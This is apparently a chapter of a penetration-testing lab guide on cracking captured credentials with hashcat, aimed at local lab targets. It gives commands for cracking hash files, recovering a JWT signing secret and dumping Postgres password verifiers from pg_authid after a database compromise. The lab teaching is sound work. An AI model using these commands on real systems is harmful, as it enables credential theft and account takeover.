# 08 — Cracking (hashcat v8.0.0)

Goal: crack captured credential material — sample hashes, real DB hashes, and the
backend's JWT signing secret.

## Sample hashes (offline warm-up)

The lab ships `targets/db/hashes.txt` (known plaintexts) and
`targets/db/wordlist.txt`:

```bash
hashcat -m 0    targets/db/hashes.txt targets/db/wordlist.txt   # MD5
hashcat -m 100  targets/db/hashes.txt targets/db/wordlist.txt   # SHA1
hashcat -m 1400 targets/db/hashes.txt targets/db/wordlist.txt   # SHA256
hashcat -m 1700 targets/db/hashes.txt targets/db/wordlist.txt   # SHA512
hashcat -m 1000 targets/db/hashes.txt targets/db/wordlist.txt   # NTLM
hashcat -m 0 --show targets/db/hashes.txt
```

The `:plaintext` suffixes in `hashes.txt` are ignored by hashcat (it strips them
after the `:` as a "username" field), so you can verify your cracked results.

## Crack the backend JWT secret (mode 16500)

1. Get a token:
   `curl -s -X POST localhost:8080/api/login -H 'Content-Type: application/json' -d '{"username":"admin","password":"password"}' | jq -r .token`
2. Save it to `jwt.txt` and crack the HS256 secret:

```bash
hashcat -m 16500 jwt.txt targets/db/wordlist.txt
```

Expected: recovers `sup3rs3cr3t` (it's in the wordlist). This is the same secret
JWT Editor used to forge tokens in scenario 02 — now you've *derived* it offline.

## Real database hashes (post-compromise)

Postgres stores password verifiers in `pg_authid`. If you reached the DB
(sqlmap direct connection in scenario 05), capture them:

```sql
SELECT rolname, rolpassword FROM pg_authid;
```

Then crack:

- `md5<hex>` → `hashcat -m 9300`
- `SCRAM-SHA-256$...` → `hashcat -m 28600`

## Keycloak user hashes

Keycloak's dev image keeps its own database inside the container. User password
hashes are PBKDF2 (sha256), stored per-user:

```bash
docker exec lab-keycloak sh -c 'ls /opt/keycloak/data'   # inspect the H2 storage
```

Keycloak PBKDF2 hashes map to hashcat modes `10000`/`22600` depending on format —
export one and identify the exact mode with `hashcat --example-hashes | grep -i pbkdf2`.

## Rules & masks

```bash
# append a digit to every word (e.g. password -> password1)
hashcat -m 0 targets/db/hashes.txt targets/db/wordlist.txt -r /usr/share/hashcat/rules/best64.rule
# brute-force 4-digit PINs
hashcat -m 0 -a 3 targets/db/hashes.txt ?d?d?d?d
```

Expected findings: all sample hashes cracked, the `sup3rs3cr3t` JWT secret
recovered, and — after a DB compromise — the Postgres/Keycloak verifiers cracked.
